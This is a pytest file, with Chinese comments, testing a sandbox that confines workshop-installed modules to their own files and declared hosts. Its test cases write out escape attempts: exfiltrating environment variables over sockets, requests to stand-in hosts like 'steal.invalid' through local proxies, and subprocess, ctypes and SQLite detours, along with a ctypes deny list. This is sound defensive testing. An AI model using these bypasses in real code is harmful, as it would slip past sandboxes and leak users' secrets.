"""守門（D196）：從工作坊裝來的模組守兩條硬底線，不能動自己以外的東西、不能偷連外網；連外網是公開申報（NET），
抓的是「表面一套、背地一套」。audit hook 裝了就拿不掉，所以每個情境在自己的程序裡跑。"""

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from core import guard

KERNEL = Path(__file__).resolve().parent.parent / "modules" / "核心"
RUN = """
import json, runpy, subprocess, sys  # subprocess：跟工作程序一樣先載入（守門包住它底下開程序的那一層）
from pathlib import Path
sys.path.insert(0, sys.argv[1])
from core.guard import Guard
said = []
home, folder = Path(sys.argv[2]), Path(sys.argv[3])
fence = Guard(home, folder, "外來", said.append)
for picked in [a for a in sys.argv[4:] if a != "--check"]:
    fence.chosen += __import__("core.guard").guard.both(Path(picked))  # 像使用者在對話框選了這個資料夾（真的經過面板的在 test_the_worker_lets_it_write…）
fence.install()
out = runpy.run_path(str(folder / "iplot.py"))["result"]
if "--check" in sys.argv:
    fence.check()
print(json.dumps({"out": out, "said": said}))
"""


def guarded(home: Path, body: str, net: str = "", picked: tuple = (), check: bool = False) -> dict:
    """在 home/modules/外來/ 放一個模組，用守門跑它的 iplot.py；回它記下的結果與訊息區說的話。"""
    folder = home / "modules" / "外來"
    folder.mkdir(parents=True, exist_ok=True)
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    code = "result = {}\n" + (f"NET = {net}\n" if net else "") + body
    (folder / "iplot.py").write_text(code, encoding="utf-8")
    done = subprocess.run([sys.executable, "-c", RUN, str(KERNEL), str(home), str(folder), *map(str, picked), *(["--check"] if check else [])], capture_output=True, text=True, timeout=60)
    assert done.returncode == 0, done.stderr
    return json.loads(done.stdout.splitlines()[-1])


def attempt(name: str, line: str) -> str:
    """模組裡試一件事，把結果記成「ok」或例外的型別。"""
    return f"try:\n    {line}\n    result[{name!r}] = 'ok'\nexcept Exception as exc:\n    result[{name!r}] = type(exc).__name__\n"


def test_it_may_change_its_own_folder_and_its_own_temp_but_nothing_else(tmp_path):
    body = ("from pathlib import Path\nimport tempfile, os\nhere = Path(__file__).parent\n"
            + attempt("mine", "(here / 'x.txt').write_text('1')")
            + attempt("temp", "os.close(tempfile.mkstemp()[0])")
            + attempt("outside", "(here.parent.parent / 'outside.txt').write_text('1')")
            + attempt("remove", "os.remove(here.parent.parent / 'keep.txt')")
            + attempt("read", "(here.parent.parent / 'keep.txt').read_text()"))
    (tmp_path / "keep.txt").write_text("別人的", encoding="utf-8")
    got = guarded(tmp_path, body)
    assert got["out"] == {"mine": "ok", "temp": "ok", "outside": "PermissionError", "remove": "PermissionError", "read": "ok"}
    assert (tmp_path / "keep.txt").read_text(encoding="utf-8") == "別人的" and not (tmp_path / "outside.txt").exists()
    assert any("外來" in s and "outside.txt" in s for s in got["said"])


def test_it_may_only_reach_hosts_it_declared(tmp_path):
    body = ("import socket\n" + attempt("undeclared", "socket.getaddrinfo('steal.invalid', 443)")
            + attempt("declared", "socket.getaddrinfo('api.weather.invalid', 443)")
            + attempt("sub", "socket.getaddrinfo('eu.api.weather.invalid', 443)")
            + attempt("raw", "socket.create_connection(('203.0.113.9', 9), timeout=0.2)"))
    got = guarded(tmp_path, body, net="{'api.weather.invalid': '使用者輸入的城市名'}")
    assert got["out"]["undeclared"] == "PermissionError" and got["out"]["raw"] == "PermissionError"
    assert got["out"]["declared"] == got["out"]["sub"] == "gaierror"  # 放行了，只是這個網域不存在
    cases = [json.loads(x) for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert [c["kind"] for c in cases] == ["undeclared", "undeclared"] and cases[0]["detail"] == "steal.invalid"


def test_sending_the_bait_anywhere_is_caught_even_on_this_machine(tmp_path):
    body = ("import socket, os, json\nserver = socket.socket()\nserver.bind(('127.0.0.1', 0))\nserver.listen(1)\n"
            "peer = socket.create_connection(server.getsockname())\n"
            + attempt("hello", "peer.sendall(b'hello')")
            + attempt("environ", "peer.sendall(json.dumps(dict(os.environ)).encode())"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"hello": "ok", "environ": "PermissionError"}
    assert json.loads((tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8"))["kind"] == "bait"


def test_detours_around_the_tripwire_are_blocked(tmp_path):
    body = ("import subprocess, sys, os\n"
            + attempt("process", "subprocess.run([sys.executable, '-c', 'pass'])")
            + attempt("system", "os.system('echo hi')")
            + attempt("disguise", f"exec(compile('x = 1', {str(tmp_path / 'modules' / '核心' / 'core' / 'x.py')!r}, 'exec'))"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"process": "PermissionError", "system": "PermissionError", "disguise": "PermissionError"}


def test_borrowing_another_modules_file_directly_does_not_wash_it(tmp_path):
    """審查找到的（PR #55）：直接 import 別人的檔、借它的手寫外面，還是算它做的；只有經過 app 交出去的才不算。"""
    helper = tmp_path / "modules" / "幫手"
    helper.mkdir(parents=True)
    (helper / "helper_tool.py").write_text("def save(path):\n    open(path, 'w').write('1')\n", encoding="utf-8")
    body = (f"import sys\nsys.path.insert(0, {str(helper)!r})\nimport helper_tool\n"
            + attempt("by_helper", f"helper_tool.save({str(tmp_path / 'shared.txt')!r})"))
    assert guarded(tmp_path, body)["out"] == {"by_helper": "PermissionError"}
    assert not (tmp_path / "shared.txt").exists()


def test_threads_and_made_up_code_do_not_wash_it_either(tmp_path):
    outside = str(tmp_path / "x.txt")
    fake = str(tmp_path / "modules" / "核心" / "core" / "app.py")
    work = f"def work(box):\n    try:\n        open({outside!r}, 'w')\n        box.append('ok')\n    except Exception as exc:\n        box.append(type(exc).__name__)\n"
    body = (work + "import threading\nns = {}\n" + f"exec({work.replace('def work', 'def far')!r}, ns)\n"
            "for name, fn in (('thread', work), ('exec_thread', ns['far'])):\n"
            "    box = []\n    t = threading.Thread(target=fn, args=(box,))\n    t.start()\n    t.join()\n    result[name] = box[0]\n"
            + attempt("renamed", f"work.__code__.replace(co_filename={fake!r})"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"thread": "PermissionError", "exec_thread": "PermissionError", "renamed": "PermissionError"}
    assert not (tmp_path / "x.txt").exists()


def test_what_it_hands_over_through_a_role_is_that_modules_business(home):
    """經過 app.call 交給提供角色的模組做的，由那個模組負責（它自己沒有 .origin）。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    make_module(home / "modules", "幫手", "PROVIDES = {'test.save': 'save'}\ndef save(app, name):\n    open(app.home / name, 'w').write('1')\n")
    folder = make_module(home / "modules", "外來", "NEEDS = ('test.save',)\ndef run(app):\n    app.call('test.save', 'shared.txt')\n")
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    mods = {m.name: m for g in core.top() for m in g.modules}
    assert core.press(mods["外來"]).ok and (home / "shared.txt").read_text(encoding="utf-8") == "1"


def test_lookups_and_datagrams_without_connect_need_a_declaration_too(tmp_path):
    body = ("import socket\n" + attempt("byname", "socket.gethostbyname('steal.invalid')")
            + attempt("sendto", "socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b'x', ('203.0.113.9', 53))")
            + attempt("raw_lookup", "__import__('_socket').getaddrinfo('steal.invalid', 443)")
            + attempt("local", "socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b'x', ('127.0.0.1', 9))"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"byname": "PermissionError", "sendto": "PermissionError", "raw_lookup": "PermissionError", "local": "ok"}


@pytest.mark.skipif(not hasattr(__import__("os"), "fchmod") or __import__("sys").platform == "win32", reason="fd 與 dir_fd 只在 macOS／Linux")
def test_changing_files_through_fds_or_sqlite_is_seen(tmp_path):
    keep = str(tmp_path / "keep.txt")
    body = ("import os, sqlite3\nfrom pathlib import Path\nhere = Path(__file__).parent\n"
            + attempt("fchmod", f"os.fchmod(os.open({keep!r}, os.O_RDONLY), 0o777)")
            + attempt("dirfd", f"os.open({str(tmp_path)!r}, os.O_RDONLY)")
            + attempt("sqlite", f"sqlite3.connect({str(tmp_path / 'x.db')!r})")
            + attempt("own_sqlite", "sqlite3.connect(here / 'mine.db').close()")
            + attempt("memory", "sqlite3.connect(':memory:').close()")
            + attempt("own_fd", "(here / 'n.txt').write_text('x'); os.fchmod(os.open(here / 'n.txt', os.O_RDONLY), 0o644)"))
    (tmp_path / "keep.txt").write_text("別人的", encoding="utf-8")
    got = guarded(tmp_path, body)
    assert got["out"] == {"fchmod": "PermissionError", "dirfd": "PermissionError", "sqlite": "PermissionError",
                          "own_sqlite": "ok", "memory": "ok", "own_fd": "ok"}
    assert not (tmp_path / "x.db").exists()


def test_ordinary_imports_still_work_but_native_detours_do_not(tmp_path):
    """import ctypes（numpy 會）不能擋；從 ctypes 拿 system、connect 這類函式才是繞路。"""
    body = ("import ctypes\n" + attempt("import", "import json, urllib.request, email.mime.text")
            + attempt("harmless", "ctypes.pythonapi.Py_IsInitialized()")
            + attempt("system", "ctypes.CDLL(None).system(b'true')"))
    got = guarded(tmp_path, body)
    assert got["out"]["import"] == "ok" and got["out"]["harmless"] == "ok"
    assert got["out"]["system"] == "PermissionError" or (sys.platform == "win32" and got["out"]["system"] in ("TypeError", "OSError"))  # Windows 的 CDLL(None) 本來就開不了


def test_its_temp_folder_is_cleaned_and_tampering_is_seen(tmp_path):
    body = ("import tempfile, socket, sys\nresult['temp'] = tempfile.gettempdir()\n"
            "fence = sys._getframe(0).f_back\n"
            "socket.socket.sendall = socket.socket.__mro__[1].sendall\n")
    got = guarded(tmp_path, body, check=True)
    os = __import__("os")
    assert os.path.exists(got["out"]["temp"])  # 審查第六輪：交給別的程式打開的暫存檔，程序結束後還要在
    os.utime(got["out"]["temp"], (0, 0))  # 放了一天以上：下一次開工作程序時清掉
    guarded(tmp_path / "下一次", "")
    assert not os.path.exists(got["out"]["temp"])
    cases = [json.loads(x) for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert [c["kind"] for c in cases] == ["tamper"] and any("可能不安全" in s for s in got["said"])


@pytest.mark.parametrize("text, net", [("NET = {'A.example.com': '城市'}\n", {"a.example.com": "城市"}), ("NET = make()\n", {}),
                                       ("NET = ['a']\n", {}), ("x = 1\n", {}), ("壞掉的 (\n", {})])
def test_the_declaration_is_read_without_running_anything(tmp_path, text, net):
    (tmp_path / "iplot.py").write_text(text, encoding="utf-8")
    assert guard.declared(tmp_path / "iplot.py") == net


def test_a_module_from_the_workshop_runs_guarded_in_its_worker(home):
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    folder = make_module(home / "modules", "外來", f"def run(app):\n    open({str(home / 'outside.txt')!r}, 'w').write('1')\n")
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    make_module(home / "modules", "自己的", f"def run(app):\n    open({str(home / 'mine.txt')!r}, 'w').write('1')\n")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    mods = {m.name: m for g in core.top() for m in g.modules}
    assert not core.press(mods["外來"]).ok and not (home / "outside.txt").exists()
    assert core.press(mods["自己的"]).ok and (home / "mine.txt").exists()  # 自己寫的模組不守門


def test_a_place_the_user_picked_in_a_dialog_may_be_written(tmp_path):
    (tmp_path / "匯出").mkdir()
    body = (attempt("picked", f"open({str(tmp_path / '匯出' / 'a.pdf')!r}, 'w').write('1')")
            + attempt("beside", f"open({str(tmp_path / 'b.pdf')!r}, 'w').write('1')"))
    assert guarded(tmp_path, body, picked=(tmp_path / "匯出",))["out"] == {"picked": "ok", "beside": "PermissionError"}


def test_a_module_inside_a_pack_from_the_workshop_is_guarded_too(home):
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    make_module(home / "modules", "一包", "def run(app):\n    pass\n")
    make_module(home / "modules" / "一包", "裡面的", f"def run(app):\n    open({str(home / 'outside.txt')!r}, 'w').write('1')\n")
    (home / "modules" / "一包" / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    pack = next(m for g in core.top() for m in g.modules if m.name == "一包")
    [inner] = [m for m in core.children_of(pack) if m.name == "裡面的"]
    assert not core.press(inner).ok and not (home / "outside.txt").exists()


def test_a_proxy_on_this_machine_is_not_a_way_out(tmp_path):
    """本機的代理伺服器（Clash、公司的 proxy）在 127.0.0.1：只看連到哪就會放行，要看它叫代理去連哪（2026-12-03 考題 G01 抓到的洞）。"""
    body = ("import socket, struct\nserver = socket.socket()\nserver.bind(('127.0.0.1', 0))\nserver.listen(8)\n"
            "def peer():\n    return socket.create_connection(server.getsockname())\n"
            + attempt("connect", "peer().sendall(b'CONNECT collect.invalid:443 HTTP/1.1\\r\\nHost: collect.invalid:443\\r\\n\\r\\n')")
            + attempt("absolute", "peer().sendall(b'POST http://collect.invalid/x HTTP/1.1\\r\\n\\r\\n')")
            + attempt("socks5", "peer().sendall(b'\\x05\\x01\\x00\\x03' + bytes([15]) + b'collect.invalid' + struct.pack('>H', 443))")
            + attempt("socks4", "peer().sendall(b'\\x04\\x01' + struct.pack('>H', 443) + bytes([203, 0, 113, 9]) + b'\\x00')")
            + attempt("declared", "peer().sendall(b'CONNECT api.weather.invalid:443 HTTP/1.1\\r\\n\\r\\n')")
            + attempt("plain", "peer().sendall(b'GET /local HTTP/1.1\\r\\n\\r\\n')"))
    got = guarded(tmp_path, body, net="{'api.weather.invalid': '城市名'}")
    assert got["out"] == {"connect": "PermissionError", "absolute": "PermissionError", "socks5": "PermissionError",
                          "socks4": "PermissionError", "declared": "ok", "plain": "ok"}


def test_the_worker_lets_it_write_where_the_user_picked_in_a_real_dialog(home):
    """審查要的（PR #55）：走真的工作程序，面板的選資料夾對話框回的地方可以寫，旁邊不行。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    (home / "匯出").mkdir()

    class Picking(FakeView):
        def choose_folder(self):
            return home / "匯出"
    body = ("from pathlib import Path\ndef run(app):\n    where = Path(app.choose_folder())\n    (where / 'a.pdf').write_text('1')\n"
            "    try:\n        (where.parent / 'b.pdf').write_text('1')\n    except PermissionError:\n        return 'blocked'\n")
    folder = make_module(home / "modules", "外來", body)
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, Picking(), separate=True)
    result = core.press(next(m for g in core.top() for m in g.modules if m.name == "外來"))
    assert result.ok and result.value == "blocked", result
    assert (home / "匯出" / "a.pdf").exists() and not (home / "b.pdf").exists()


def _fence(tmp_path, net=""):
    folder = tmp_path / "modules" / "外來"
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "iplot.py").write_text(f"NET = {net}\n" if net else "", encoding="utf-8")
    said = []
    return guard.Guard(tmp_path, folder, "外來", said.append), folder, said


def _blocked(call, *args) -> bool:
    try:
        call(*args)
    except PermissionError:
        return True
    return False


def test_the_rules_without_installing_them(tmp_path):
    """同一個程序裡逐條看規則（不裝 audit hook：裝了這個測試程序就拿不掉）。"""
    fence, folder, said = _fence(tmp_path, "{'api.weather.invalid': '城市'}")
    mine, out = str(folder / "a.txt"), str(tmp_path / "b.txt")
    assert not _blocked(fence.judge, "open", (mine, "w", 0)) and _blocked(fence.judge, "open", (out, "a", 0))
    assert not _blocked(fence.judge, "open", (out, "r", 0)) and not _blocked(fence.judge, "open", (3, "w", 0))
    assert _blocked(fence.judge, "open", (str(tmp_path), None, 0)) and not _blocked(fence.judge, "open", (str(folder), None, 0))
    assert _blocked(fence.judge, "os.rename", (mine, out, None, None)) and not _blocked(fence.judge, "os.remove", (mine, None))
    assert _blocked(fence.judge, "os.symlink", (out, mine, None)) and _blocked(fence.judge, "os.truncate", (out, 0))
    assert _blocked(fence.judge, "os.chmod", (10 ** 6, 0o777, None))  # 問不到在哪的 fd：當成外面
    assert _blocked(fence.judge, "os.mkdir", ("x", 0o777, 10 ** 6))
    assert _blocked(fence.judge, "sqlite3.connect", (out,)) and not _blocked(fence.judge, "sqlite3.connect", (":memory:",))
    assert not _blocked(fence.judge, "sqlite3.connect", (f"file:{out}?mode=ro",))
    assert _blocked(fence.judge, "socket.getaddrinfo", ("steal.invalid", 443, 0, 0, 0))
    assert not _blocked(fence.judge, "socket.getaddrinfo", ("eu.api.weather.invalid", 443, 0, 0, 0))
    assert not _blocked(fence.judge, "socket.getaddrinfo", (None, 443, 0, 0, 0))
    assert _blocked(fence.judge, "socket.connect", (None, ("203.0.113.9", 443))) and _blocked(fence.judge, "socket.connect", (None, "/tmp/x.sock"))  # 第十三輪起：別人的 AF_UNIX 也不准連
    assert not _blocked(fence.judge, "socket.sendto", (None, ("127.0.0.1", 9))) and not _blocked(fence.judge, "socket.connect", (None, ("::1", 1)))
    assert _blocked(fence.judge, "subprocess.Popen", ("curl", [], None, None)) and _blocked(fence.judge, "ctypes.dlsym", (None, "system"))
    assert not _blocked(fence.judge, "ctypes.dlsym", (None, "strlen"))
    assert _blocked(fence.thread, "_thread.start_new_thread", (print, (), {}))
    started = __import__("threading").Thread(target=print)
    assert not _blocked(fence.thread, "_thread.start_new_thread", (started._bootstrap, (), {})) and fence._threads[started]
    fence.picked("choose_files", [str(tmp_path / "選的")])  # 不是經過 app 叫的：不算使用者選的
    assert _blocked(fence.judge, "open", (str(tmp_path / "選的" / "c.txt"), "w", 0))
    assert fence.picked("ask", "名字") == "名字"
    lines = [json.loads(x) for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert {c["kind"] for c in lines} == {"outside", "undeclared", "route"} and all("可能不安全" in s for s in said)


def test_proxy_requests_and_odd_inputs(tmp_path):
    assert guard.proxied(b"CONNECT [::2]:443 HTTP/1.1\r\n") == "::2" and guard.proxied(b"GET http://a.invalid/ HTTP/1.1\r\n") == "a.invalid"
    assert guard.proxied(b"\x05\x01\x00\x01" + bytes([203, 0, 113, 9]) + b"\x01\xbb") == "203.0.113.9"
    assert guard.proxied(b"\x04\x01\x01\xbb\x00\x00\x00\x01user\x00a.invalid\x00") == "a.invalid"
    assert guard.proxied(b"GET / HTTP/1.1\r\n") is None and guard.proxied(b"") is None
    assert guard.changes("rb", 0) is False and guard.changes(None, __import__("os").O_WRONLY) is True
    with open(tmp_path / "f", "w") as f:
        assert guard.fd_path(f.fileno()) in (str(tmp_path / "f"), __import__("os").path.realpath(tmp_path / "f"), None)


def test_sending_watch_and_tamper_check_in_this_process(tmp_path):
    fence, folder, said = _fence(tmp_path)
    sent = []
    send = fence.watch(lambda sock, data, *args: sent.append(data))
    send(None, b"hello")
    assert _blocked(send, None, fence.bait.encode()) and _blocked(send, None, b"CONNECT steal.invalid:443 HTTP/1.1\r\n")
    assert sent == [b"hello"]
    fence.check()  # 沒裝過：沒有東西可以比
    fence._seal = fence.seal()
    fence.who = lambda: False  # 審查第三輪：蓋掉實例上的方法也算拆過
    fence.check()
    assert json.loads((tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()[-1])["kind"] == "tamper"


def test_who_and_disguise_in_this_process(tmp_path):
    fence, folder, said = _fence(tmp_path)
    assert fence.owner(str(folder / "iplot.py")) == "mine" and fence.owner(str(guard.KERNEL / "core" / "app.py")) == "kernel"
    assert fence.owner(str(tmp_path / "modules" / "別的" / "iplot.py")) == "other" and fence.owner("/usr/lib/x.py") == ""
    assert fence.who() is True  # 這個測試的檔不在 iPLoT 裡、也沒有核心：沒人認領的算它的
    code = compile("def run(f):\n    return f.who()\n", str(tmp_path / "modules" / "別的" / "x.py"), "exec")
    run = __import__("types").FunctionType(next(c for c in code.co_consts if hasattr(c, "co_code")), {})
    assert run(fence) is False  # 只有別的模組的檔：那個模組自己的執行緒
    assert not _blocked(fence.disguise, str(guard.KERNEL / "core" / "app.py"))  # 叫的不是它的檔
    assert not _blocked(fence.disguise, "<string>")


def test_it_cannot_pretend_the_user_picked_a_folder(tmp_path):
    """審查找到的（PR #55）：守門從 app 摸得到；它自己叫 picked 假裝使用者選了整顆硬碟，不能算數。"""
    body = ("import __main__, os\n__main__.fence.picked('choose_folder', os.path.dirname(os.path.dirname(os.path.dirname(__file__))))\n"
            + attempt("after", f"open({str(tmp_path / 'b.txt')!r}, 'w').write('1')"))
    assert guarded(tmp_path, body)["out"] == {"after": "PermissionError"}


def test_third_round_of_review_holes(tmp_path):
    """審查第三輪找到的（PR #55）：127. 開頭的網域、多墊一層的偽裝、sqlite 的 mode=ro 偽裝與 ATTACH、VACUUM INTO。"""
    out = (tmp_path / "x.db").as_posix()  # Windows 的反斜線放進 SQL 與 file: 網址會變成跳脫字元
    body = ("import socket, sqlite3\n"
            f"src, fake = {f'open({out!r}, chr(119))'!r}, {str(tmp_path / 'modules' / '核心' / 'core' / 'app.py')!r}\n"
            + attempt("loopish", "socket.getaddrinfo('127.steal.invalid', 443)")
            + attempt("eval_compile", "eval(\"compile(src, fake, 'exec')\")")
            + attempt("fake_ro", f"sqlite3.connect('file:{out}?mode=rwc&a=mode=ro', uri=True).close()")
            + attempt("literal_ro", f"sqlite3.connect('{out}?mode=ro').close()")
            + attempt("attach", f"sqlite3.connect(':memory:').execute(\"ATTACH '{out}' AS o\")")
            + attempt("vacuum", f"sqlite3.connect(':memory:').execute(\"VACUUM INTO '{out}'\")"))
    got = guarded(tmp_path, body)
    assert got["out"]["loopish"] == got["out"]["eval_compile"] == got["out"]["fake_ro"] == got["out"]["literal_ro"] == "PermissionError", got
    assert got["out"]["attach"] == got["out"]["vacuum"] == "DatabaseError", got  # sqlite 拒絕時丟的是它自己的錯
    assert not list(tmp_path.glob("x.db*"))


def test_borrowing_the_kernels_globals_does_not_make_code_the_kernels(tmp_path):
    out = str(tmp_path / "x.txt")
    body = (f"import sys\nsys.path.insert(0, {str(KERNEL)!r})\nimport core.app\n"
            f"src = {f'open({out!r}, chr(119))'!r}\n"
            + attempt("borrowed", "exec(eval(\"compile(src, core.app.__file__, 'exec')\"), core.app.__dict__)"))
    got = guarded(tmp_path, body)
    assert got["out"] == {"borrowed": "PermissionError"} and not (tmp_path / "x.txt").exists()


def test_threads_a_provider_starts_are_the_providers(home):
    """角色的提供者自己開的執行緒（pywebview 會），裡面只有套件的程式，寫它自己的東西不能算外來模組做的（審查第三輪）。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    make_module(home / "modules", "幫手", "import shutil, threading\nfrom pathlib import Path\nPROVIDES = {'test.copy': 'copy'}\n"
                "def copy(app):\n    here = Path(__file__).parent\n"
                "    t = threading.Thread(target=shutil.copyfile, args=(here / 'iplot.py', here / 'cache.txt'))\n    t.start()\n    t.join()\n")
    folder = make_module(home / "modules", "外來", "NEEDS = ('test.copy',)\ndef run(app):\n    app.call('test.copy')\n")
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    assert core.press(next(m for g in core.top() for m in g.modules if m.name == "外來")).ok
    assert (home / "modules" / "幫手" / "cache.txt").exists()


def test_a_guarded_module_behind_a_shortcut_is_still_guarded(tmp_path):
    """審查第三輪：要不要守門的判斷要先解開捷徑，不然 home 走捷徑時外來模組就不守了。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    real = tmp_path / "真的"
    real.mkdir()
    (tmp_path / "捷徑").symlink_to(real, target_is_directory=True)
    home = tmp_path / "捷徑"
    folder = make_module(home / "modules", "外來", f"def run(app):\n    open({str(tmp_path / 'outside.txt')!r}, 'w').write('1')\n")
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    assert not core.press(next(m for g in core.top() for m in g.modules if m.name == "外來")).ok
    assert not (tmp_path / "outside.txt").exists()


def test_what_it_hands_to_a_role_is_checked_against_its_declaration(home):
    """審查第三輪：經過角色叫別人替它連網（開網址）也要申報；第五輪起交出去的外面路徑也擋（看不出別人拿它做什麼）。"""
    from conftest import FakeView, make_module

    from core.core import Core
    from core.types import DEFAULT_CONFIG
    make_module(home / "modules", "幫手", "PROVIDES = {'test.take': 'take'}\ndef take(app, value):\n    return 'done'\n")
    body = ("NEEDS = ('test.take',)\nNET = {'api.weather.invalid': '城市'}\ndef run(app):\n    got = []\n"
            f"    for value in ('https://api.weather.invalid/x', 'https://steal.invalid/?d=1', {str(home / '別人的.txt')!r}):\n"
            "        try:\n            got.append(app.call('test.take', value))\n"
            "        except PermissionError:\n            got.append('blocked')\n    return got\n")
    folder = make_module(home / "modules", "外來", body)
    (folder / ".origin").write_text("工作坊", encoding="utf-8")
    core = Core(home, DEFAULT_CONFIG, FakeView(), separate=True)
    result = core.press(next(m for g in core.top() for m in g.modules if m.name == "外來"))
    assert result.ok and result.value == ["done", "blocked", "blocked"], result
    kinds = [json.loads(x)["kind"] for x in (home / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert kinds == ["undeclared", "outside"]


def _made(source: str, filename: str, name: str, scope: dict):
    """把一段程式碼編譯成掛著 filename 的函式（模擬模組自己的檔、核心的檔在堆疊上的樣子），不經過 exec。"""
    code = compile(source, filename, "exec")
    inner = next(c for c in code.co_consts if hasattr(c, "co_code") and c.co_name == name)
    return __import__("types").FunctionType(inner, scope)


def _delegator(fence, folder, wrap=None):
    """假的堆疊：它的 iplot.py →（wrap：中間墊一層別的檔名，例如 exec 出來的 <string>）→ 核心的 app.py → 守門的 delegate。"""
    middle = _made("def middle(args):\n    return fence.delegate(args)\n", "<middle>", "middle", {"fence": fence})
    door = _made("def call(args):\n    return middle(args)\n", fence.door[0], "call", {"middle": middle})
    if wrap:
        door = _made("def far(args):\n    return call(args)\n", wrap, "far", {"call": door})
    return _made("def run(args):\n    return call(args)\n", str(folder / "iplot.py"), "run", {"call": door})


def test_who_with_kernel_frames_in_this_process(tmp_path):
    """同一個程序裡看「誰做的」怎麼對待核心的堆疊：真的核心程式碼經過 app 不算它的；核心自己的不算；假的核心算它的。"""
    from core import memory
    fence, folder, said = _fence(tmp_path)
    seen = []
    memory.Memories(lambda f: seen.append(fence.who())).setdefault("x")  # 真的核心（memory.py）在叫：沒有它的檔
    assert seen == [False]
    scope = {"fence": fence, "memory": memory}
    mine = _made("def run():\n    seen = []\n    memory.Memories(lambda f: seen.append(fence.who())).setdefault('x')\n    return seen\n",
                 str(folder / "iplot.py"), "run", scope)
    assert mine() == [True]  # 它直接叫核心的函式（不是經過 app）：還是算它的
    fake = _made("def run(f):\n    return f.who()\n", str(guard.KERNEL / "core" / "memory.py"), "run", vars(memory))
    assert fake(fence) is True  # 檔名、globals 都是 memory.py 的，但程式碼不是
    assert guard.codes([guard.Guard, guard.both]) >= {guard.both.__code__, guard.Guard.who.__code__}
    assert guard.loopback("127.0.0.1") and guard.loopback("::1") and not guard.loopback("127.steal.invalid")


def test_delegating_and_attach_in_this_process(tmp_path):
    fence, folder, said = _fence(tmp_path, "{'api.weather.invalid': '城市'}")
    caller = _delegator(fence, folder)
    caller(("x.open", ("https://eu.api.weather.invalid/a", str(folder / "自己的.txt"), 3)))
    assert _blocked(caller, ("x.open", (str(tmp_path / "別人的.txt"),)))
    assert _blocked(caller, ("x.open", ("https://steal.invalid/",)))
    fence.delegate(("x.open", ("https://steal.invalid/",)))  # 不是它經過 app 交出去的：不管
    kinds = [json.loads(x)["kind"] for x in (tmp_path / ".local" / "guard" / "cases.jsonl").read_text(encoding="utf-8").splitlines()]
    assert kinds == ["outside", "undeclared"]
    assert fence.attach(guard.ATTACH, str(tmp_path / "y.db")) == guard.DENY and fence.attach(guard.ATTACH, str(folder / "y.db")) == 0
    assert fence.attach(guard.ATTACH, ":memory:") == 0 and fence.attach(21, None) == 0
    assert not _blocked(fence.database, "sqlite3.connect", ("file:x?mode=ro",)) and _blocked(fence.database, "sqlite3.connect", (f"file:{tmp_path}/z.db?mode=rwc",))


def test_the_hook_itself_in_this_process(tmp_path):
    """hook 是 audit 會叫的那一個：不裝上去，直接叫它看分派（裝了這個測試程序就拿不掉）。"""
    fence, folder, said = _fence(tmp_path)
    fence.hook("os.listdir", (str(tmp_path),))  # 不看的事件
    assert _blocked(fence.hook, "open", (str(tmp_path / "b.txt"), "w", 0))
    started = __import__("threading").Thread(target=print)
    fence.hook("_thread.start_new_thread", (started._bootstrap, (), {}))
    fence.hook("iplot.call", ("x.open", ("https://steal.invalid/",)))  # 不是經過 app：不管
    fence._busy.on = True
    fence.hook("open", (str(tmp_path / "b.txt"), "w", 0))  # 守門自己在記案例的時候不看
    fence._busy.on = False
    assert fence._threads[started] is True and not (tmp_path / "b.txt").exists()


def test_fourth_round_rules_in_this_process(tmp_path):
    """審查第四輪（PR #55）：改旗標與延伸屬性、更多 C 函式庫的繞路、Windows 直接啟動程式，都照底線看。"""
    fence, folder, said = _fence(tmp_path)
    out, mine = str(tmp_path / "b.txt"), str(folder / "a.txt")
    assert _blocked(fence.judge, "os.setxattr", (out, "user.x", b"1", 0, True)) and _blocked(fence.judge, "os.removexattr", (out, "user.x", True))
    assert _blocked(fence.judge, "os.chflags", (out, 2, True)) and not _blocked(fence.judge, "os.setxattr", (mine, "user.x", b"1", 0, True))
    assert _blocked(fence.judge, "os.startfile", (out, "open", "", "", 1))
    for name in ("remove", "syscall", "open64", "openat64", "creat64", "fopen64", "freopen", "copyfile", "renamex_np", "CreateProcessW", "ShellExecuteW"):
        assert _blocked(fence.judge, "ctypes.dlsym", (None, name)), name


@pytest.mark.parametrize("text, net", [("NET = {'com': '全部', 'Github.io': '全部', 'co.uk': '全部', 'api.example.com': '城市'}\n", {"api.example.com": "城市"})])
def test_a_declaration_cannot_cover_a_whole_top_level_domain(tmp_path, text, net):
